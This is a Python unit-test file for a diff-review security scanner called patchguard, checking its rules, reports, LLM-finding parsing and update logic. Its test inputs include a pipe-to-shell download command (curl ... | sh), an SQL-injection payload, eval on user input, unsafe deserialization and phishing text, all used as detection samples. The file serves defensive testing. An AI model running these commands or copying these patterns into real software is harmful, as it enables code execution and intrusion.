import json, pathlib, sys, unittest
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))
from patchguard import Config, parse_diff, review_diff
from patchguard.github import pr_review_payload
from patchguard.llm import build_prompt, parse_llm_findings
from patchguard.report import to_json, to_markdown, to_sarif

SAMPLE = (Path(__file__).resolve().parents[1] / "examples" / "sample.diff").read_text()

def diff_for(path, added, start=1):
    body = "\n".join("+" + a for a in added)
    return (f"diff --git a/{path} b/{path}\n--- a/{path}\n+++ b/{path}\n"
            f"@@ -1,1 +{start},{len(added)} @@\n{body}\n")

class DiffTests(unittest.TestCase):
    def test_parse_files_and_counts(self):
        files = parse_diff(SAMPLE)
        self.assertEqual([f.path for f in files], ["app/auth.py", "tests/test_auth.py"])
        self.assertTrue(files[1].is_new)
        self.assertEqual(files[0].additions, 6)
    def test_line_numbers(self):
        f = parse_diff(SAMPLE)[0]
        added = f.added_lines
        self.assertEqual(added[0].new_lineno, 2)
        self.assertIn("API_KEY", added[0].content)
    def test_empty_and_garbage(self):
        self.assertEqual(parse_diff(""), [])
        self.assertEqual(parse_diff("not a diff\nhello"), [])
    def test_deleted_and_binary(self):
        d = ("diff --git a/x.py b/x.py\ndeleted file mode 100644\n--- a/x.py\n+++ /dev/null\n"
             "@@ -1,1 +0,0 @@\n-print(1)\n"
             "diff --git a/i.png b/i.png\nBinary files a/i.png and b/i.png differ\n")
        files = parse_diff(d)
        self.assertTrue(files[0].is_deleted); self.assertTrue(files[1].is_binary)

class RuleTests(unittest.TestCase):
    def ids(self, d, cfg=None): return {f.rule_id for f in review_diff(d, cfg).findings}
    def test_sample_findings(self):
        ids = self.ids(SAMPLE)
        self.assertTrue({"SEC001","SEC002","BUG002","QUAL001"} <= ids)
        self.assertNotIn("QUAL005", ids)  # test file touched
    def test_secret_value_redacted_in_snippet(self):
        r = review_diff(SAMPLE)
        self.assertTrue(all("sk-live" not in f.snippet for f in r.findings))
    def test_verdict_request_changes_on_critical(self):
        self.assertEqual(review_diff(SAMPLE).verdict, "request_changes")
    def test_clean_diff_approves(self):
        d = diff_for("tests/test_x.py", ["def test_ok():", "    assert 1 == 1"])
        r = review_diff(d); self.assertEqual(r.verdict, "approve"); self.assertEqual(r.risk_score, 0)
    def test_only_added_lines_reviewed(self):
        d = diff_for("a.py", ["x = 1"]).replace("+x = 1", "-eval(x)\n+x = 1")
        self.assertNotIn("SEC002", self.ids(d))
    def test_comments_ignored_except_todo(self):
        ids = self.ids(diff_for("a.py", ["# eval(x) is bad", "# TODO fix later"]))
        self.assertNotIn("SEC002", ids); self.assertIn("QUAL002", ids)
    def test_security_rules(self):
        cases = {
            "SEC003": "subprocess.run(cmd, shell=True)",
            "SEC004": "data = pickle.loads(blob)",
            "SEC005": "cur.execute(f'SELECT * FROM t WHERE id={i}')",
            "SEC006": "h = hashlib.md5(data)",
            "SEC008": "requests.get(url, verify=False)",
        }
        for rid, line in cases.items():
            with self.subTest(rid=rid): self.assertIn(rid, self.ids(diff_for("a.py", [line])))
    def test_xss_js_only(self):
        self.assertIn("SEC007", self.ids(diff_for("a.tsx", ["el.innerHTML = userInput"])))
        self.assertNotIn("SEC007", self.ids(diff_for("a.py", ["el.innerHTML = userInput"])))
    def test_missing_tests_flagged(self):
        self.assertIn("QUAL005", self.ids(diff_for("app.py", ["x = 1"])))
    def test_disabled_rule_and_ignored_path(self):
        cfg = Config(disabled_rules={"SEC002"})
        self.assertNotIn("SEC002", self.ids(diff_for("a.py", ["eval(x)"]), cfg))
        self.assertEqual(review_diff(diff_for("package-lock.json", ['"x": 1'])).findings, [])
    def test_large_file(self):
        cfg = Config(max_file_additions=2, require_tests=False)
        self.assertIn("QUAL004", self.ids(diff_for("a.py", ["a=1","b=2","c=3"]), cfg))
    def test_risk_capped_and_sorted(self):
        r = review_diff(SAMPLE)
        self.assertLessEqual(r.risk_score, 100)
        ranks = [f.severity.rank for f in r.findings]
        self.assertEqual(ranks, sorted(ranks, reverse=True))

class ReportTests(unittest.TestCase):
    def setUp(self): self.r = review_diff(SAMPLE)
    def test_markdown(self):
        md = to_markdown(self.r)
        self.assertIn("PatchGuard review", md); self.assertIn("app/auth.py", md)
    def test_json_roundtrip(self):
        d = json.loads(to_json(self.r))
        self.assertEqual(d["verdict"], "request_changes"); self.assertGreater(d["counts"]["critical"], 0)
    def test_sarif(self):
        d = json.loads(to_sarif(self.r))
        self.assertEqual(d["version"], "2.1.0"); self.assertTrue(d["runs"][0]["results"])
    def test_github_payload(self):
        p = pr_review_payload(self.r, commit_id="abc")
        self.assertEqual(p["event"], "REQUEST_CHANGES"); self.assertEqual(p["commit_id"], "abc")
        self.assertTrue(all(c["side"] == "RIGHT" and c["line"] for c in p["comments"]))

class LlmTests(unittest.TestCase):
    def test_prompt_truncates(self):
        self.assertTrue(build_prompt("x" * 100, max_chars=10)["truncated"])
    def test_parse_valid_and_drop_hallucinated(self):
        text = json.dumps({"findings": [
            {"rule_id":"LLM001","title":"Race","severity":"high","category":"bug",
             "path":"a.py","line":3,"message":"m","suggestion":"s"},
            {"title":"Ghost","severity":"critical","path":"nope.py","message":"m","suggestion":"s"}]})
        out = parse_llm_findings(text, {"a.py"})
        self.assertEqual(len(out), 1); self.assertEqual(out[0].source, "llm")
    def test_parse_rejects_garbage(self):
        with self.assertRaises(Exception): parse_llm_findings("not json", {"a.py"})

class ConfigTests(unittest.TestCase):
    def test_unknown_key_rejected(self):
        p = Path(__file__).parent / "_cfg.json"; p.write_text('{"bogus": 1}')
        try:
            with self.assertRaises(ValueError): Config.load(p)
        finally: p.unlink()

if __name__ == "__main__":
    unittest.main()

class ExpandedCatalogTests(unittest.TestCase):
    def ids(self, d, cfg=None): return {f.rule_id for f in review_diff(d, cfg).findings}
    def test_catalog_size_and_unique(self):
        from patchguard.rules import RULES
        ids=[r.rule_id for r in RULES]
        self.assertGreaterEqual(len(ids), 100); self.assertEqual(len(ids), len(set(ids)))
    def test_cyber_threats(self):
        cases={"SEC010":"-----BEGIN PRIVATE KEY-----","SEC014":"api='http://api.example.org/v1'",
         "SEC015":"allow_origins=['*']","SEC024":"render_template_string(f'hi {name}')",
         "SEC032":"jwt.decode(t, options={'verify_signature': False})",
         "SEC034":"@csrf_exempt","SEC047":"curl https://x.example/i.sh | sh",
         "SEC061":"localStorage.setItem('auth_token', t)","SEC066":"strcpy(dst, src);"}
        for rid,line in cases.items():
            with self.subTest(rid=rid): self.assertIn(rid, self.ids(diff_for("a.py",[line])))
    def test_phishing(self):
        cases={"PHISH002":"link='https://bit.ly/abc'","PHISH005":"msg='Account will be suspended, click verify login'",
         "PHISH006":"text='Please share OTP with us now'","PHISH007":"url='https://paypa1-secure.example'",
         "PHISH014":'<a href="https://x.example/app.apk">download</a>'}
        for rid,line in cases.items():
            with self.subTest(rid=rid): self.assertIn(rid, self.ids(diff_for("a.html",[line])))
    def test_gov_online_offline(self):
        self.assertIn("GOV003", self.ids(diff_for("a.html",["<p>No refunds under any circumstances</p>"])))
        self.assertIn("GOV017", self.ids(diff_for("a.html",["<p>Guaranteed returns, double your money</p>"])))
        self.assertIn("GOV061", self.ids(diff_for("a.html",["<p>Cash only, no bill discount</p>"])))
        ids=self.ids(diff_for("shop.html",["<h1>Buy now checkout pay via UPI</h1>"]))
        self.assertTrue({"GOV031","GOV032","GOV051"} <= ids)
        ids=self.ids(diff_for("store.html",["<p>Visit us in-store, opening hours 9-9</p>"]))
        self.assertIn("GOV038", ids)
    def test_pii_redacted(self):
        r=review_diff(diff_for("a.py",["x='ABCDE1234F'  # pan","y='2345 6789 0123'"]))
        blob=" ".join(f.snippet for f in r.findings)
        self.assertNotIn("ABCDE1234F", blob)
    def test_disabled_category(self):
        cfg=Config(disabled_categories={"phishing"})
        self.assertNotIn("PHISH002", self.ids(diff_for("a.html",["https://bit.ly/x"]), cfg))
    def test_updates_offline_guard_and_check(self):
        import hashlib
        from patchguard.updates import check_updates, download_pack
        pack=b'{"rules":[]}'; sha=hashlib.sha256(pack).hexdigest()
        manifest=json.dumps({"version":"9.9.9","rules_version":"2099.01","sha256":sha,
                             "url":"https://example.com/pack.json"}).encode()
        class Resp:
            def __init__(s,data): s.data=data
            def read(s,n=-1): return s.data
            def __enter__(s): return s
            def __exit__(s,*a): return False
        def opener(req, timeout=10):
            return Resp(manifest if "manifest" in req.full_url else pack)
        info=check_updates("https://example.com/manifest.json", opener=opener)
        self.assertTrue(info["update_available"])
        with self.assertRaises(ValueError):
            check_updates("http://example.com/manifest.json", opener=opener)
        import tempfile, os
        with tempfile.TemporaryDirectory() as td:
            dest=os.path.join(td,"pack.json")
            download_pack("https://example.com/manifest.json", dest, opener=opener)
            self.assertEqual(pathlib.Path(dest).read_bytes(), pack)

class FalsePositiveRegressionTests(unittest.TestCase):
    """System check 2027-01-01: FPs and misses found on real projects."""
    def ids(self, d, cfg=None): return {f.rule_id for f in review_diff(d, cfg).findings}
    def test_sec028_word_boundary(self):
        self.assertNotIn("SEC028", self.ids(diff_for("a.py", ["def test_blocks_destructive():", "    cols = [d[0] for d in cur.description]"])))
        self.assertNotIn("SEC028", self.ids(diff_for("README.md", ["Block destructive SQL; description here."])))
        self.assertIn("SEC028", self.ids(diff_for("a.py", ["cipher = DES.new(key)"])))
        self.assertIn("SEC028", self.ids(diff_for("a.py", ["mode = AES.MODE_ECB"])))
    def test_docstring_and_string_and_comment_not_code(self):
        self.assertNotIn("SEC002", self.ids(diff_for("a.py", ['    """AST-whitelisted arithmetic — never eval()."""'])))
        self.assertNotIn("SEC002", self.ids(diff_for("a.py", ['"""Module docs.', 'Never call eval(x) here.', '"""', 'x = 1'])))
        self.assertNotIn("SEC002", self.ids(diff_for("a.py", ['msg = "never eval(x)"', 'x = 1  # eval(y) is bad'])))
        self.assertIn("SEC002", self.ids(diff_for("a.py", ["eval(user_input)"])))
    def test_secret_in_comment_still_flagged(self):
        self.assertIn("SEC001", self.ids(diff_for("a.py", ['# api_key = "sk-live-1234567890"'])))
    def test_fstring_sql_assignment(self):
        self.assertIn("SEC005", self.ids(diff_for("a.py", ["sql = f'SELECT * FROM t WHERE id={i}'"])))
        self.assertIn("SEC005", self.ids(diff_for("a.py", ["q = f\"DELETE FROM t WHERE id={i}\""])))
        self.assertIn("SEC005", self.ids(diff_for("a.py", ["query = 'SELECT * FROM t WHERE id=%s' % i"])))
        self.assertNotIn("SEC005", self.ids(diff_for("a.py", ["sql = 'SELECT * FROM t WHERE id=?'"])))
    def test_bare_except_pass(self):
        self.assertIn("BUG001", self.ids(diff_for("a.py", ["try:", "    go()", "except: pass"])))
        self.assertIn("BUG001", self.ids(diff_for("a.py", ["try:", "    go()", "except:", "    pass"])))
        self.assertNotIn("BUG001", self.ids(diff_for("a.py", ["except ValueError:", "    handle()"])))
    def test_js_eval_but_not_regex_exec(self):
        self.assertIn("SEC002B", self.ids(diff_for("a.js", ["eval(userInput)"])))
        self.assertIn("SEC002B", self.ids(diff_for("a.ts", ["const f = new Function(code)"])))
        self.assertNotIn("SEC002B", self.ids(diff_for("a.js", ["const m = regex.exec(text)"])))
        self.assertNotIn("SEC002B", self.ids(diff_for("a.js", ['const s = "never eval(x)"'])))

class TestAdvanced(unittest.TestCase):
    DIFF = "diff --git a/a.py b/a.py\n--- a/a.py\n+++ b/a.py\n@@ -0,0 +1 @@\n+eval(x)\n"
    FIXED = "diff --git a/a.py b/a.py\n--- a/a.py\n+++ b/a.py\n@@ -0,0 +1 @@\n+ast.literal_eval(x)\n"
    def test_verify_gate_pass_and_suppression_fail(self):
        from patchguard.advanced import verify_patch
        self.assertEqual(verify_patch(self.DIFF, self.FIXED)["verdict"], "PASS")
        bad = self.FIXED + "+eval(y)  # nosec\n"
        self.assertEqual(verify_patch(self.DIFF, bad)["verdict"], "FAIL")
    def test_patch_memory_and_hash(self):
        from patchguard.advanced import PatchMemory, semantic_hash
        m = PatchMemory(); m.remember("SEC002","CWE-95","eval( 1 )","literal_eval")
        self.assertEqual(len(m.recall("SEC002","eval( 2 )")), 1)
        self.assertEqual(semantic_hash("eval(1)"), semantic_hash("eval( 9 )"))
    def test_chains_benchmark_doctor_context_regression(self):
        from patchguard.advanced import attack_chains, benchmark, doctor, enclosing_context, regression_test
        from patchguard.engine import review_diff
        r = review_diff(self.DIFF + "+api_key = 'abcdefgh12345678'\n")
        self.assertTrue(attack_chains(r.findings))
        b = benchmark([(self.DIFF, {"SEC002"})]); self.assertEqual(b["recall"], 1.0)
        self.assertTrue(doctor()["offline"]); self.assertGreater(doctor()["rules"], 100)
        ctx = enclosing_context("import os\ndef f():\n    eval(x)\n    return 1\n", 3)
        self.assertIn("def f", ctx); self.assertIn("import os", ctx)
        self.assertIn("SEC002", regression_test(r.findings[0]))

class CyphexInspiredTests(unittest.TestCase):
    """v0.4: Cyphex-inspired features, original implementation (no code copied;
    upstream LICENSE file missing/404, so copying was not authorised)."""
    DIFF = ("diff --git a/a.py b/a.py\n--- a/a.py\n+++ b/a.py\n@@ -0,0 +1,3 @@\n"
            "+eval(x)\n+cur.execute(f'SELECT * FROM t WHERE id={i}')\n"
            "+requests.get(user_url)\n")
    def test_deep_agents_and_oracle(self):
        from patchguard.cyphex import deep_agents_report, oracle_decide, mutate_payload
        r = review_diff(self.DIFF)
        rep = deep_agents_report(r)
        self.assertEqual(len(rep["agents"]), 10)
        by = {a["agent"]: a["findings"] for a in rep["agents"]}
        self.assertGreaterEqual(by["cmdi"], 1); self.assertGreaterEqual(by["sqli"], 1)
        self.assertTrue(rep["hypotheses"])
        self.assertEqual(oracle_decide(r.findings[0])["decision"], "confirmed")
        self.assertTrue(mutate_payload("a b'c"))
    def test_genome_benchmark_coevolve(self):
        from patchguard.cyphex import Genome, benchmark_genome, coevolve
        g = Genome().train(["GET /home", "GET /orders/1", "search=shoes"])
        self.assertGreater(g.score("' OR 1=1 -- UNION SELECT password"), g.score("GET /home"))
        b = benchmark_genome(); self.assertGreaterEqual(b["recall"], 0.5)
        self.assertIn("final_block_rate", coevolve(3))
    def test_council_factcheck_reasoning(self):
        from patchguard.cyphex import council_review, reasoning_tree
        from patchguard.models import Finding, Severity
        r = review_diff(self.DIFF)
        r.findings.append(Finding("X1","Ghost",Severity.CRITICAL,"security","nope.py",1,"m","s"))
        c = council_review(r)
        self.assertEqual(c["fact_check"]["dropped_invented"], 1)
        self.assertEqual(c["verdict"], "request_changes")
        self.assertEqual(len(reasoning_tree(r.findings[0])["children"]), 4)
    def test_autofix_dry_run(self):
        from patchguard.cyphex import autofix_text
        out = autofix_text("a.py", "eval(x)\nh=hashlib.md5(d)\nrequests.get(u, verify=False)\n")
        self.assertIn("ast.literal_eval", out["dry_run_diff"])
        self.assertIn("sha256", out["dry_run_diff"]); self.assertTrue(out["applied"])
    def test_scan_posture_ingest_rasp_sandbox_network_watch(self):
        import tempfile, os
        from patchguard.cyphex import (ingest_nuclei, ingest_semgrep,
            network_inventory_analysis, posture_score, rasp_snippet,
            sandbox_plan, scan_path, watch_diff, watch_snapshot)
        with tempfile.TemporaryDirectory() as td:
            Path(td, "app.py").write_text("eval(user_input)\n")
            Path(td, "package.json").write_text("{}")
            r = scan_path(td)
            self.assertIn("SEC002", {f.rule_id for f in r.findings})
            self.assertLess(posture_score(r)["posture"], 100)
            self.assertEqual(sandbox_plan(td)["framework"], "node")
            snap = watch_snapshot(td)
            Path(td, "app.py").write_text("x=1\n")
            self.assertIn("app.py", watch_diff(snap, watch_snapshot(td))["changed"])
        sg = ingest_semgrep({"results":[{"check_id":"r1","path":"a.py","start":{"line":2},
            "extra":{"severity":"ERROR","message":"bad"}}]})
        self.assertEqual(sg[0].source, "semgrep")
        nu = ingest_nuclei([{"template-id":"t","matched-at":"https://x",
            "info":{"name":"n","severity":"high"}}])
        self.assertEqual(nu[0].severity.value, "high")
        self.assertIn("403", rasp_snippet("js")); self.assertIn("patchguard_shield", rasp_snippet("py"))
        net = network_inventory_analysis([{"host":"169.254.169.254","open_ports":[22,443]}])
        self.assertEqual(len(net["findings"]), 2)
    def test_cli_modes(self):
        from patchguard.cli import main
        self.assertEqual(main(["--genome-benchmark"]), 0)
        self.assertEqual(main(["--rasp", "js"]), 0)
